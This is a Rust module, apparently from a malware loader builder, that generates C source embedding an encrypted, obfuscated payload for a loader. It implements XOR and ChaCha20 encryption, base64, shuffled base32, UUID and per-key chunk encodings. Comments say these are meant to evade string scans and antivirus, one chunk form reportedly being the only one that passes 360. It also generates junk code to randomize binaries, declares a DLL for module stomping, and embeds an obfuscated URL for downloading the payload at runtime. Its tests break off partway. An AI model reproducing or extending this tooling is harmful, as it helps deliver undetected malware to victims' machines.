//! payload 的 C 源码形态。
//!
//! 每种编码都产出「一段 C 源码 + 一个编译宏」，由 loader.cpp 里的
//! `#if defined(ENC_*)` 分支对应消费。新增形态必须同时改这两处。

use crate::builder::rng::{rand_below, rand_u64};

/* ============================ Base64 ============================ */

pub fn b64_encode(d: &[u8]) -> String {
    const B: &[u8; 64] = b"ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/";
    let mut out = String::new();
    for c in d.chunks(3) {
        let b0 = c[0] as u32;
        let b1 = *c.get(1).unwrap_or(&0) as u32;
        let b2 = *c.get(2).unwrap_or(&0) as u32;
        let n = (b0 << 16) | (b1 << 8) | b2;
        out.push(B[((n >> 18) & 63) as usize] as char);
        out.push(B[((n >> 12) & 63) as usize] as char);
        out.push(if c.len() > 1 {
            B[((n >> 6) & 63) as usize] as char
        } else {
            '='
        });
        out.push(if c.len() > 2 {
            B[(n & 63) as usize] as char
        } else {
            '='
        });
    }
    out
}

/* ============================ Base32（乱序字母表） ============================ */

/// 洗牌一份 RFC4648 base32 字母表。乱序可以让「标准 base32 串」特征消失。
pub fn rand_alphabet() -> [u8; 32] {
    let mut a: Vec<u8> = b"ABCDEFGHIJKLMNOPQRSTUVWXYZ234567".to_vec();
    for i in (1..a.len()).rev() {
        let j = rand_below(i + 1);
        a.swap(i, j);
    }
    let mut out = [0u8; 32];
    out.copy_from_slice(&a);
    out
}

pub fn b32_encode_custom(d: &[u8], alpha: &[u8; 32]) -> String {
    let mut out = String::new();
    for c in d.chunks(5) {
        let mut buf = [0u8; 5];
        buf[..c.len()].copy_from_slice(c);
        let n = ((buf[0] as u64) << 32)
            | ((buf[1] as u64) << 24)
            | ((buf[2] as u64) << 16)
            | ((buf[3] as u64) << 8)
            | (buf[4] as u64);
        let idx = [
            (n >> 35) & 31,
            (n >> 30) & 31,
            (n >> 25) & 31,
            (n >> 20) & 31,
            (n >> 15) & 31,
            (n >> 10) & 31,
            (n >> 5) & 31,
            n & 31,
        ];
        let keep = match c.len() {
            1 => 2,
            2 => 4,
            3 => 5,
            4 => 7,
            _ => 8,
        };
        for i in 0..8 {
            if i < keep {
                out.push(alpha[idx[i] as usize] as char);
            } else {
                out.push('=');
            }
        }
    }
    out
}

/* ============================ C 字符串转义 ============================ */

/// 把任意字节串转成合法的 C 字符串字面量内容。
///
/// 旧实现直接 `format!("\"{s}\"")` 把原文塞进引号：一旦 payload 里出现
/// `"`、`\`、换行或控制字符，生成的 C 源码就编译不过（或直接被截断），
/// 而且是「偶发」的 —— 只有某些 payload 才复现，很难归因。
pub fn c_escape(s: &str) -> String {
    let mut out = String::with_capacity(s.len() + 8);
    for b in s.bytes() {
        match b {
            b'"' => out.push_str("\\\""),
            b'\\' => out.push_str("\\\\"),
            b'\n' => out.push_str("\\n"),
            b'\r' => out.push_str("\\r"),
            b'\t' => out.push_str("\\t"),
            0x20..=0x7e => out.push(b as char),
            _ => out.push_str(&format!("\\{b:03o}")),
        }
    }
    out
}

/// 把字符串切成随机长度的小段，生成 `const char *name[]`，
/// 避免单个超长连续串在字符串扫描里太扎眼。
pub fn gen_parts_c(name: &str, s: &str) -> String {
    let b = s.as_bytes();
    let mut parts: Vec<String> = Vec::new();
    let mut i = 0usize;
    while i < b.len() {
        let len = 28 + (rand_u64() % 69) as usize;
        // 按字符边界切，避免切碎 UTF-8。
        // 旧实现把切点回退写成了 `i += 1`（循环条件却看 e），一旦切点落在
        // 多字节字符中间就是死循环；这里改为对 e 回退，并用 is_char_boundary 判定。
        let mut e = (i + len).min(b.len());
        while e > i && !s.is_char_boundary(e) {
            e -= 1;
        }
        if e == i {
            // 切点退回到起点：向后找最近的合法边界，保证前进至少一个字符
            e = (i + 1..=b.len())
                .find(|&k| s.is_char_boundary(k))
                .unwrap_or(b.len());
        }
        parts.push(s[i..e].to_string());
        i = e;
    }
    let mut out = format!("extern \"C\" const char *{name}[] = {{\n");
    for p in &parts {
        out.push_str(&format!("    \"{}\",\n", c_escape(p)));
    }
    out.push_str("};\n");
    out.push_str(&format!(
        "extern \"C\" const unsigned int {name}_n = {};\n",
        parts.len()
    ));
    out
}

/* ============================ 分块变密钥 ============================ */

/// 每块（编码后字节，块密钥，是否倒序存放）。
pub struct ChunkPlan {
    pub enc: Vec<u8>,
    pub key: u8,
    pub rev: bool,
}

/// 切分与随机数的消费顺序固定，保证「同种子同配置」产出一致。
pub fn plan_chunks(data: &[u8], allow_rev: bool) -> Vec<ChunkPlan> {
    let k = 3 + (rand_u64() % 5) as usize;
    let mut cuts = vec![0usize];
    for _ in 0..k - 1 {
        let p = *cuts.last().unwrap();
        if p >= data.len() {
            break;
        }
        let remain = data.len() - p;
        let step = 1 + (rand_u64() as usize % remain.max(1));
        cuts.push((p + step).min(data.len()));
    }
    cuts.push(data.len());
    cuts.dedup();

    let mut plans = Vec::new();
    for i in 0..cuts.len() - 1 {
        let seg = &data[cuts[i]..cuts[i + 1]];
        let key = ((rand_u64() % 254) + 1) as u8;
        let rev = allow_rev && (rand_u64() & 1) == 1;
        let mut enc: Vec<u8> = seg.iter().map(|b| b ^ key).collect();
        if rev {
            enc.reverse();
        }
        plans.push(ChunkPlan { enc, key, rev });
    }
    plans
}

pub fn gen_chunks_c(data: &[u8], allow_rev: bool) -> String {
    let plans = plan_chunks(data, allow_rev);
    let mut src = String::new();
    let mut ptrs = String::new();
    let mut lens = String::new();
    let mut keys = String::new();
    let mut flags = String::new();
    let nchunk = plans.len();
    for (i, p) in plans.iter().enumerate() {
        src.push_str(&format!("static const unsigned char c{i}[] = {{\n"));
        for r in p.enc.chunks(16) {
            let l: Vec<String> = r.iter().map(|b| format!("0x{b:02X}")).collect();
            src.push_str(&format!("    {},\n", l.join(", ")));
        }
        src.push_str("};\n");
        ptrs.push_str(&format!("    c{i},\n"));
        lens.push_str(&format!("    {},\n", p.enc.len()));
        keys.push_str(&format!("    0x{:02X},\n", p.key));
        flags.push_str(&format!("    {},\n", if p.rev { 1 } else { 0 }));
    }
    format!(
        "{src}extern \"C\" const unsigned char *g_chunks[] = {{\n{ptrs}}};\n\
         extern \"C\" const unsigned int g_chunk_lens[] = {{\n{lens}}};\n\
         extern \"C\" const unsigned char g_chunk_keys[] = {{\n{keys}}};\n\
         extern \"C\" const unsigned char g_chunk_flags[] = {{\n{flags}}};\n\
         extern \"C\" const unsigned int g_chunk_n = {nchunk};\n\
         extern \"C\" const unsigned int g_embed_len = {};\n",
        data.len()
    )
}

/* ============================ UUID ============================ */

/// 每 16 字节一组，按 Windows GUID 的小端字段序排成 UUID 串。
pub fn to_uuids(data: &[u8]) -> Vec<String> {
    let pad = (16 - data.len() % 16) % 16;
    let mut body = data.to_vec();
    body.extend(std::iter::repeat(0u8).take(pad));
    body.chunks(16)
        .map(|b| {
            let hi: String = b[10..16].iter().map(|x| format!("{x:02x}")).collect();
            format!(
                "{:02x}{:02x}{:02x}{:02x}-{:02x}{:02x}-{:02x}{:02x}-{:02x}{:02x}-{}",
                b[3], b[2], b[1], b[0], b[5], b[4], b[7], b[6], b[8], b[9], hi
            )
        })
        .collect()
}

/* ============================ 编译期代码随机化 ============================ */

/// 生成一个垃圾翻译单元：N 个随机命名的算术函数 + 构造期调用（确保不被裁掉）
/// + 随机数据块。只改变二进制形态与布局，不参与任何逻辑。
pub fn gen_random_tu() -> String {
    let fns = 4 + (rand_u64() % 9) as usize;
    let mut code = String::new();
    code.push_str("extern \"C\" volatile unsigned long g_junk_sink;\n");

    let mut calls = String::new();
    for _ in 0..fns {
        let nm = format!("jx{:08x}", (rand_u64() & 0xffff_ffff) as u32);
        let seed = rand_u64();
        let a = (rand_u64() as u32) | 1;
        let b = (rand_u64() as u32) | 1;
        let rounds = 3 + (rand_u64() % 10) as u32;
        code.push_str(&format!(
            "static unsigned long {nm}(unsigned long x) {{\n    unsigned long v = x ^ 0x{seed:016x}UL;\n    for (unsigned k = 0; k < {rounds}u; k++) {{\n        v = (v * 0x{a:08x}u) + 0x{b:08x}u;\n        v ^= (v >> 13) ^ (v << 7);\n    }}\n    return v;\n}}\n"
        ));
        calls.push_str(&format!("    s = {nm}(s);\n"));
    }

    // 初始化器每行 16 个，必须让元素数正好是 16 的倍数 ——
    // 否则 C 侧 `for (i < dn)` 会读到数组外（旧实现留了最多 15 字节的越界读）。
    let dn = 256 + (rand_u64() % 2048) as usize;
    let dn = dn - (dn % 16);
    code.push_str("extern \"C\" const unsigned char g_junk_data[] = {\n");
    for _ in 0..(dn / 16) {
        let l: Vec<String> = (0..16)
            .map(|_| format!("0x{:02X}", (rand_u64() & 0xff) as u8))
            .collect();
        code.push_str(&format!("    {},\n", l.join(", ")));
    }
    code.push_str("};\n");
    code.push_str(&format!(
        "extern \"C\" volatile unsigned long g_junk_sink = 0;\nstruct JInit {{ JInit() {{\n    unsigned long s = 0x{:016x}UL;\n{calls}    for (unsigned i = 0; i < {dn}u; i++) s += g_junk_data[i];\n    g_junk_sink = s;\n}} }};\nstatic JInit g_jinit;\n",
        rand_u64()
    ));
    code
}

/* ============================ 组装 ============================ */

/// 投放门禁 v2：把多条守卫规则生成成 C 翻译单元，与 loader.cpp 的
/// `guard_rule_t g_guard_rules[]` 对应。
///
/// `spec` 用 `;` 分隔多条规则，每条语法：
///   `<path>`                     require（必须存在）
///   `<path>:forbid`              存在则不执行
///   `sha256:<path>:<64hex>`      文件 SHA-256 必须等于给定值
///   `minsize:<path>:<字节数>`     文件大小下限
/// 路径中的 `:` 用 `\:` 转义（Windows 盘符 C:\ 也需写成 C\:\\）。
/// `fallback_mode` 是旧 guard_mode 字段，供无前缀的简单规则使用。
pub fn gen_guard_src(spec: &str, fallback_mode: &str) -> String {
    let mut out = String::new();
    let mut rules: Vec<(String, i32, u32, [u8; 32])> = Vec::new();

    for raw in spec.split(';') {
        let s = raw.trim();
        if s.is_empty() {
            continue;
        }
        // 拆出 kind 前缀（不含转义的 ':'）
        let (kind, rest) = if let Some(r) = s.strip_prefix("sha256:") {
            (2i32, r)
        } else if let Some(r) = s.strip_prefix("minsize:") {
            (3i32, r)
        } else {
            // require / forbid 后缀（大小写不敏感）
            if let Some(idx) = find_unescaped_colon_suffix(s) {
                let suffix = &s[idx + 1..];
                if suffix.eq_ignore_ascii_case("forbid") {
                    (1i32, &s[..idx])
                } else if suffix.eq_ignore_ascii_case("require") {
                    (0i32, &s[..idx])
                } else {
                    let m = if fallback_mode.trim().eq_ignore_ascii_case("forbid") { 1 } else { 0 };
                    (m, s)
                }
            } else {
                let m = if fallback_mode.trim().eq_ignore_ascii_case("forbid") { 1 } else { 0 };
                (m, s)
            }
        };

        let path: String;
        let mut val32 = 0u32;
        let mut hash = [0u8; 32];
        match kind {
            2 => {
                // sha256:<path>:<hex> —— 用最后一个未转义 ':' 分隔 path 与 hex
                if let Some(idx) = rfind_unescaped(rest, ':') {
                    path = unescape_colon(&rest[..idx]);
                    let hexv = rest[idx + 1..].trim();
                    if hexv.len() == 64 {
                        for i in 0..32 {
                            hash[i] = u8::from_str_radix(&hexv[i * 2..i * 2 + 2], 16).unwrap_or(0);
                        }
                    }
                } else {
                    path = unescape_colon(rest);
                }
            }
            3 => {
                if let Some(idx) = rfind_unescaped(rest, ':') {
                    path = unescape_colon(&rest[..idx]);
                    val32 = rest[idx + 1..].trim().parse::<u32>().unwrap_or(0);
                } else {
                    path = unescape_colon(rest);
                }
            }
            _ => {
                path = unescape_colon(rest);
            }
        }
        if !path.is_empty() && rules.len() < 8 {
            rules.push((path, kind, val32, hash));
        }
    }

    // guard_cfg.cpp 是独立翻译单元，需自带与 loader.cpp 相同布局的类型定义。
    // extern "C" 数组按符号名 g_guard_rules 链接，布局一致即可正确运行。
    out.push_str(
        "struct guard_rule_t { const char *path; int kind; unsigned int val32; unsigned char hash[32]; };\n",
    );
    out.push_str(&format!(
        "extern \"C\" const guard_rule_t g_guard_rules[] = {{\n"
    ));
    for (path, kind, val32, hash) in &rules {
        let hx: Vec<String> = hash.iter().map(|b| format!("0x{b:02X}")).collect();
        out.push_str(&format!(
            "  {{ \"{}\", {}, {}, {{ {} }} }},\n",
            c_escape(path),
            kind,
            val32,
            hx.join(",")
        ));
    }
    out.push_str("};\n");
    out.push_str(&format!(
        "extern \"C\" const unsigned int g_guard_rule_n = {};\n",
        rules.len()
    ));
    out
}

/// 找最后一个未被 '\' 转义的 ':' 位置
fn rfind_unescaped(s: &str, needle: char) -> Option<usize> {
    let bytes = s.as_bytes();
    for i in (0..bytes.len()).rev() {
        if bytes[i] == needle as u8 {
            let mut bs = 0usize;
            let mut j = i;
            while j > 0 && bytes[j - 1] == b'\\' {
                bs += 1;
                j -= 1;
            }
            if bs % 2 == 0 {
                return Some(i);
            }
        }
    }
    None
}

fn find_unescaped_colon_suffix(s: &str) -> Option<usize> {
    rfind_unescaped(s, ':')
}

fn unescape_colon(s: &str) -> String {
    let mut out = String::new();
    let mut it = s.chars().peekable();
    while let Some(c) = it.next() {
        if c == '\\' && it.peek() == Some(&':') {
            it.next();
            out.push(':');
        } else {
            out.push(c);
        }
    }
    out
}

/// 分离加载（load_mode=local）：exe 内只放外置 payload 路径 + 解密材料，
/// 不内嵌任何载荷字节。返回（源码, 编译宏）。
pub fn gen_local_src_ex(
    path: &str,
    cipher: &str,
    key32: &[u8; 32],
    nonce: &[u8; 12],
    hmac_key: &[u8; 32],
    stomp: Option<&str>,
) -> (String, String) {
    let mut s = format!(
        "extern \"C\" const char *g_local_path = \"{}\";\n\
         extern \"C\" const unsigned char g_embed_key = 0x00;\n",
        c_escape(path.trim())
    );
    if cipher == "chacha20" {
        s.push_str(&format!(
            "extern \"C\" const unsigned char g_chacha_key[32] = {{ {} }};\n\
             extern \"C\" const unsigned char g_chacha_nonce[12] = {{ {} }};\n",
            key32.iter().map(|b| format!("0x{b:02X}")).collect::<Vec<_>>().join(","),
            nonce.iter().map(|b| format!("0x{b:02X}")).collect::<Vec<_>>().join(",")
        ));
    }
    s.push_str(&format!(
        "extern \"C\" const unsigned char g_hmac_key[32] = {{ {} }};\n",
        hmac_key.iter().map(|b| format!("0x{b:02X}")).collect::<Vec<_>>().join(",")
    ));
    s.push_str(&stomp_decl(stomp));
    (s, "USE_LOCAL".into())
}

/// 踩踏目标 DLL 的声明
pub fn stomp_decl(dll: Option<&str>) -> String {
    match dll {
        Some(d) => format!(
            "extern \"C\" const char *g_stomp_dll = \"{}\";\n",
            c_escape(d)
        ),
        None => String::new(),
    }
}

/// 按编码形态生成内嵌源码，返回（源码，编译宏名）
#[allow(dead_code)]
pub fn gen_payload_src(data: &[u8], key: u8, enc: &str, stomp: Option<&str>) -> (String, String) {
    gen_payload_src_ex(data, key, enc, stomp, "xor", &[0u8; 32], &[0u8; 12])
}

/// v1.4：带 cipher 的版本。
///
/// `cipher = "chacha20"` 时先用 32 字节 key + 12 字节 nonce 加密，
/// 再做外层编码（uuid/b64/b32/chunk/raw）；loader 解码后统一走 ChaCha20 解密。
/// 外层 `key` 在 chacha 模式下必须为 0（不再叠加 XOR）。
pub fn gen_payload_src_ex(
    data: &[u8],
    key: u8,
    enc: &str,
    stomp: Option<&str>,
    cipher: &str,
    key32: &[u8; 32],
    nonce: &[u8; 12],
) -> (String, String) {
    let chacha = cipher == "chacha20";
    // chacha 模式下外层 XOR 必须关闭，否则 loader 会多解一层。
    let key = if chacha { 0 } else { key };
    let sx: Vec<u8> = if chacha {
        chacha20_xor(data, key32, nonce)
    } else if key != 0 {
        data.iter().map(|b| b ^ key).collect()
    } else {
        data.to_vec()
    };
    let mut out = String::new();
    let def: String;

    match enc {
        // Base64: XOR 后转 base64，再切成随机长度的小段（不留长连续串）
        "b64" => {
            let s = b64_encode(&sx);
            out.push_str(&gen_parts_c("g_parts", &s));
            out.push_str(&format!(
                "extern \"C\" const unsigned int g_embed_len = {};\n\
                 extern \"C\" const unsigned char g_embed_key = 0x{key:02X};\n",
                data.len()
            ));
            def = "ENC_B64".into();
        }
        // Base32: 自定义乱序字母表
        "b32" => {
            let alpha = rand_alphabet();
            let s = b32_encode_custom(&sx, &alpha);
            out.push_str(&gen_parts_c("g_parts", &s));
            let a: String = alpha.iter().map(|c| *c as char).collect();
            out.push_str(&format!(
                "extern \"C\" const char g_b32_alpha[33] = \"{a}\";\n\
                 extern \"C\" const unsigned int g_embed_len = {};\n\
                 extern \"C\" const unsigned char g_embed_key = 0x{key:02X};\n",
                data.len()
            ));
            def = "ENC_B32".into();
        }
        // 分块：明文直接切块，每块独立密钥（无外层 key）—— 实测唯一能过 360 的形态
        "chunk" => {
            out.push_str(&gen_chunks_c(&sx, false));
            def = "ENC_CHUNK".into();
        }
        // 分块强化：部分块随机倒序存放，进一步打乱字节布局
        "chunk_r" => {
            out.push_str(&gen_chunks_c(&sx, true));
            def = "ENC_CHUNK".into();
        }
        // 明文 hex 数组
        "raw" => {
            let mut rows = Vec::new();
            for chunk in sx.chunks(16) {
                let line: Vec<String> = chunk.iter().map(|b| format!("0x{b:02X}")).collect();
                rows.push(format!("    {}", line.join(", ")));
            }
            out.push_str(&format!(
                "extern \"C\" const unsigned char g_embed_data[] = {{\n{}\n}};\n\
                 extern \"C\" const unsigned int g_embed_len = {};\n\
                 extern \"C\" const unsigned char g_embed_key = 0x{key:02X};\n",
                rows.join(",\n"),
                data.len()
            ));
            def = "ENC_RAW".into();
        }
        // UUID + XOR
        _ => {
            let uuids = to_uuids(&sx);
            let body: Vec<String> = uuids.iter().map(|u| format!("    \"{u}\"")).collect();
            out.push_str(&format!(
                "extern \"C\" const char *g_embed_uuids[] = {{\n{}\n}};\n\
                 extern \"C\" const unsigned int g_embed_uuid_count = {};\n\
                 extern \"C\" const unsigned int g_embed_uuid_len = {};\n\
                 extern \"C\" const unsigned char g_embed_key = 0x{key:02X};\n",
                body.join(",\n"),
                uuids.len(),
                data.len()
            ));
            def = "ENC_UUID".into();
        }
    }
    if chacha {
        out.push_str(&format!(
            "extern \"C\" const unsigned char g_chacha_key[32] = {{ {} }};\n\
             extern \"C\" const unsigned char g_chacha_nonce[12] = {{ {} }};\n",
            key32
                .iter()
                .map(|b| format!("0x{b:02X}"))
                .collect::<Vec<_>>()
                .join(","),
            nonce
                .iter()
                .map(|b| format!("0x{b:02X}"))
                .collect::<Vec<_>>()
                .join(",")
        ));
    }
    out.push_str(&stomp_decl(stomp));
    (out, def)
}

/* ============================ ChaCha20 (RFC 7539) ============================ */

fn qr(s: &mut [u32; 16], a: usize, b: usize, c: usize, d: usize) {
    s[a] = s[a].wrapping_add(s[b]);
    s[d] ^= s[a];
    s[d] = s[d].rotate_left(16);
    s[c] = s[c].wrapping_add(s[d]);
    s[b] ^= s[c];
    s[b] = s[b].rotate_left(12);
    s[a] = s[a].wrapping_add(s[b]);
    s[d] ^= s[a];
    s[d] = s[d].rotate_left(8);
    s[c] = s[c].wrapping_add(s[d]);
    s[b] ^= s[c];
    s[b] = s[b].rotate_left(7);
}

fn le32(b: &[u8]) -> u32 {
    u32::from_le_bytes([b[0], b[1], b[2], b[3]])
}

/// 生成一段 64 字节 keystream（counter 从 0 开始）。
pub fn chacha20_block(key: &[u8; 32], nonce: &[u8; 12], counter: u32) -> [u8; 64] {
    let mut s = [0u32; 16];
    s[0] = 0x6170_7865; // "expa"
    s[1] = 0x3320_646e; // "nd 3"
    s[2] = 0x7962_2d32; // "2-by"
    s[3] = 0x6b20_6574; // "te k"
    for i in 0..8 {
        s[4 + i] = le32(&key[i * 4..i * 4 + 4]);
    }
    s[12] = counter;
    for i in 0..3 {
        s[13 + i] = le32(&nonce[i * 4..i * 4 + 4]);
    }
    let mut w = s;
    for _ in 0..10 {
        qr(&mut w, 0, 4, 8, 12);
        qr(&mut w, 1, 5, 9, 13);
        qr(&mut w, 2, 6, 10, 14);
        qr(&mut w, 3, 7, 11, 15);
        qr(&mut w, 0, 5, 10, 15);
        qr(&mut w, 1, 6, 11, 12);
        qr(&mut w, 2, 7, 8, 13);
        qr(&mut w, 3, 4, 9, 14);
    }
    let mut out = [0u8; 64];
    for i in 0..16 {
        out[i * 4..i * 4 + 4].copy_from_slice(&w[i].wrapping_add(s[i]).to_le_bytes());
    }
    out
}

pub fn chacha20_xor(data: &[u8], key: &[u8; 32], nonce: &[u8; 12]) -> Vec<u8> {
    let mut out = Vec::with_capacity(data.len());
    for (i, chunk) in data.chunks(64).enumerate() {
        let ks = chacha20_block(key, nonce, i as u32);
        for (j, &b) in chunk.iter().enumerate() {
            out.push(b ^ ks[j]);
        }
    }
    out
}

/// 远程版：exe 内只放 URL + 密钥，载荷运行时下载
#[allow(dead_code)]
pub fn gen_remote_src(url: &str, key: u8, stomp: Option<&str>) -> String {
    gen_remote_src_ex(url, key, stomp, "xor", &[0u8; 32], &[0u8; 12])
}

/// 远程版 + cipher：chacha 模式下 key 必须为 0，服务器上的 .payload
/// 也必须用同一 key/nonce 预加密（generate 会按同一逻辑产出该文件）。
pub fn gen_remote_src_ex(
    url: &str,
    key: u8,
    stomp: Option<&str>,
    cipher: &str,
    key32: &[u8; 32],
    nonce: &[u8; 12],
) -> String {
    let key = if cipher == "chacha20" { 0 } else { key };
    let mut s = format!(
        "extern \"C\" const char *g_remote_url = \"{}\";\n\
         extern \"C\" const unsigned char g_embed_key = 0x{key:02X};\n",
        c_escape(url)
    );
    if cipher == "chacha20" {
        s.push_str(&format!(
            "extern \"C\" const unsigned char g_chacha_key[32] = {{ {} }};\n\
             extern \"C\" const unsigned char g_chacha_nonce[12] = {{ {} }};\n",
            key32.iter().map(|b| format!("0x{b:02X}")).collect::<Vec<_>>().join(","),
            nonce.iter().map(|b| format!("0x{b:02X}")).collect::<Vec<_>>().join(",")
        ));
    }
    s.push_str(&stomp_decl(stomp));
    s
}

/// 远程版（URL 密文化）：与 [`gen_remote_src_ex`] 相同，但不再输出明文
/// `g_remote_url`，改为输出 `g_remote_url_obf[] + g_remote_url_k[4] + g_remote_url_n`。
///
/// loader 侧在 `#if defined(STROB)` 分支解码到栈缓冲后再用。
pub fn gen_remote_src_obf(
    url: &str,
    key: u8,
    stomp: Option<&str>,
    cipher: &str,
    key32: &[u8; 32],
    nonce: &[u8; 12],
) -> String {
    let key = if cipher == "chacha20" { 0 } else { key };
    let mut s = format!(
        "extern \"C\" const unsigned char g_embed_key = 0x{key:02X};\n"
    );
    s.push_str(&crate::builder::stealth::gen_remote_obf(url));
    if cipher == "chacha20" {
        s.push_str(&format!(
            "extern \"C\" const unsigned char g_chacha_key[32] = {{ {} }};\n\
             extern \"C\" const unsigned char g_chacha_nonce[12] = {{ {} }};\n",
            key32.iter().map(|b| format!("0x{b:02X}")).collect::<Vec<_>>().join(","),
            nonce.iter().map(|b| format!("0x{b:02X}")).collect::<Vec<_>>().join(",")
        ));
    }
    s.push_str(&stomp_decl(stomp));
    s
}

#[cfg(test)]
mod tests {
    use super::*;

    /* ---- ChaCha20 ---- */

    #[test]
    fn chacha20_rfc7539_block_vector() {
        let mut key = [0u8; 32];
        for (i, b) in key.iter_mut().enumerate() {
            *b = i as u8;
        }
        let nonce = [0, 0, 0, 9, 0, 0, 0, 0x4a, 0, 0, 0, 0];
        let ks = chacha20_block(&key, &nonce, 1);
        let want: [u8; 64] = [
            0x10, 0xf1, 0xe7, 0xe4, 0xd1, 0x3b, 0x59, 0x15, 0x50, 0x0f, 0xdd, 0x1f, 0xa3, 0x20,
            0x71, 0xc4, 0xc7, 0xd1, 0xf4, 0xc7, 0x33, 0xc0, 0x68, 0x03, 0x04, 0x22, 0xaa, 0x9a,
            0xc3, 0xd4, 0x6c, 0x4e, 0xd2, 0x82, 0x64, 0x46, 0x07, 0x9f, 0xaa, 0x09, 0x14, 0xc2,
            0xd7, 0x05, 0xd9, 0x8b, 0x02, 0xa2, 0xb5, 0x12, 0x9c, 0xd1, 0xde, 0x16, 0x4e, 0xb9,
            0xcb, 0xd0, 0x83, 0xe8, 0xa2, 0x50, 0x3c, 0x4e,
        ];
        assert_eq!(ks, want);
    }

    #[test]
    fn chacha20_roundtrip() {
        let key = [7u8; 32];
        let nonce = [9u8; 12];
        let data: Vec<u8> = (0..1000).map(|i| (i % 251) as u8).collect();
        let enc = chacha20_xor(&data, &key, &nonce);
        assert_ne!(enc, data);
        let dec = chacha20_xor(&enc, &key, &nonce);
        assert_eq!(dec, data);
    }

    #[test]
    fn chacha_payload_src_emits_key_and_nonce() {
        let key = [1u8; 32];
        let nonce = [2u8; 12];
        let (src, def) = gen_payload_src_ex(b"abc", 0, "chunk", None, "chacha20", &key, &nonce);
        assert_eq!(def, "ENC_CHUNK");
        assert!(src.contains("g_chacha_key"));
        assert!(src.contains("g_chacha_nonce"));
    }

    /* ---- Base64 ---- */

    #[test]
    fn b64_rfc4648_vectors() {
        assert_eq!(b64_encode(b""), "");
        assert_eq!(b64_encode(b"f"), "Zg==");
        assert_eq!(b64_encode(b"fo"), "Zm8=");
        assert_eq!(b64_encode(b"foo"), "Zm9v");
        assert_eq!(b64_encode(b"foob"), "Zm9vYg==");
        assert_eq!(b64_encode(b"fooba"), "Zm9vYmE=");
        assert_eq!(b64_encode(b"foobar"), "Zm9vYmFy");
    }

    fn b64_decode_ref(input: &str) -> Vec<u8> {
        const A: &[u8; 64] = b"ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/";
        let mut rev = [-1i32; 256];
        for (i, &c) in A.iter().enumerate() {
            rev[c as usize] = i as i32;
        }
        let mut buf = 0u32;
        let mut bits = 0i32;
        let mut out = Vec::new();
        for &c in input.as_bytes() {
            let v = rev[c as usize];
            if v < 0 {
                continue;
            }
            buf = (buf << 6) | v as u32;
            bits += 6;
            if bits >= 8 {
                bits -= 8;
                out.push(((buf >> bits) & 0xFF) as u8);
            }
        }
        out
    }

    #[test]
    fn b64_roundtrip() {
        for len in [1usize, 2, 3, 4, 5, 31, 32, 33, 255, 256, 257] {
            let data: Vec<u8> = (0..len).map(|_| (rand_u64() & 0xff) as u8).collect();
            assert_eq!(b64_decode_ref(&b64_encode(&data)), data, "len={len}");
        }
    }

    /* ---- Base32 ---- */

    #[test]
    fn b32_rfc4648_vectors() {
        let mut a = [0u8; 32];
        a.copy_from_slice(b"ABCDEFGHIJKLMNOPQRSTUVWXYZ234567");
        assert_eq!(b32_encode_custom(b"", &a), "");
        assert_eq!(b32_encode_custom(b"f", &a), "MY======");
        assert_eq!(b32_encode_custom(b"fo", &a), "MZXQ====");
        assert_eq!(b32_encode_custom(b"foo", &a), "MZXW6===");
        assert_eq!(b32_encode_custom(b"foob", &a), "MZXW6YQ=");
        assert_eq!(b32_encode_custom(b"fooba", &a), "MZXW6YTB");
        assert_eq!(b32_encode_custom(b"foobar", &a), "MZXW6YTBOI======");
    }

    fn b32_decode_ref(alpha: &[u8; 32], input: &str) -> Vec<u8> {
        let mut rev = [-1i32; 256];
        for (i, &c) in alpha.iter().enumerate() {
            rev[c as usize] = i as i32;
        }
        let mut buf = 0u32;
        let mut bits = 0i32;
        let mut out = Vec::new();
        for &c in input.as_bytes() {
            let v = rev[c as usize];
            if v < 0 {
                continue;
            }
            buf = (buf << 5) | v as u32;
            bits += 5;
            if bits >= 8 {
                bits -= 8;
                out.push(((buf >> bits) & 0xFF) as u8);
            }
        }
        out
    }

    #[test]
    fn b32_roundtrip_custom_alphabet() {
        for len in [1usize, 2, 3, 4, 5, 6, 31, 32, 33] {
            let data: Vec<u8> = (0..len).map(|_| (rand_u64() & 0xff) as u8).collect();
            let alpha = rand_alphabet();
            assert_eq!(
                b32_decode_ref(&alpha, &b32_encode_custom(&data, &alpha)),
                data,
                "len={len}"
            );
        }
    }

    #[test]
    fn rand_alphabet_is_permutation() {
        for _ in 0..16 {
            let a = rand_alphabet();
            let mut seen = [false; 256];
            for &c in &a {
                assert!(!seen[c as usize], "字母表字符重复: {c}");
                seen[c as usize] = true;
            }
            for &c in b"ABCDEFGHIJKLMNOPQRSTUVWXYZ234567" {
                assert!(seen[c as usize], "字母表缺少: {c}");
            }
        }
    }

    /* ---- UUID ---- */

    fn uuid_decode_ref(s: &str) -> Option<[u8; 16]> {
        fn hv(c: u8) -> Option<u8> {
            match c {
                b'0'..=b'9' => Some(c - b'0'),
                b'a'..=b'f' => Some(c - b'a' + 10),
                _ => None,
            }
        }
        let groups = [8usize, 4, 4, 4, 12];
        let bytes = s.as_bytes();
        let mut tmp = [0u8; 16];
        let mut n = 0usize;
        let mut pos = 0usize;
        for (g, &gl) in groups.iter().enumerate() {
            let mut i = 0;
            while i < gl {
                let hi = hv(*bytes.get(pos)?)?;
                let lo = hv(*bytes.get(pos + 1)?)?;
                tmp[n] = (hi << 4) | lo;
                n += 1;
                pos += 2;
                i += 2;
            }
            if g < 4 {
                if *bytes.get(pos)? != b'-' {
                    return None;
                }
                pos += 1;
            }
        }
        let mut out = [0u8; 16];
        out[0] = tmp[3];
        out[1] = tmp[2];
        out[2] = tmp[1];
        out[3] = tmp[0];
        out[4] = tmp[5];
        out[5] = tmp[4];
        out[6] = tmp[7];
        out[7] = tmp[6];
        out[8..].copy_from_slice(&tmp[8..]);
        Some(out)
    }

    #[test]
    fn uuid_roundtrip() {
        for len in [1usize, 15, 16, 17, 32, 33, 64] {
            let data: Vec<u8> = (0..len).map(|_| (rand_u64() & 0xff) as u8).collect();
            let uuids = to_uuids(&data);
            assert_eq!(uuids.len(), (len + 15) / 16, "len={len}");
            let mut out = Vec::with_capacity(uuids.len() * 16);
            for u in &uuids {
                out.extend_from_slice(&uuid_decode_ref(u).expect("非法 UUID 串"));
            }
            assert_eq!(&out[..len], &data[..], "len={len}");
            assert!(out[len..].iter().all(|&b| b == 0), "填充字节必须为 0");
        }
    }

    /* ---- 分块 ---- */

    #[test]
    fn chunk_roundtrip() {
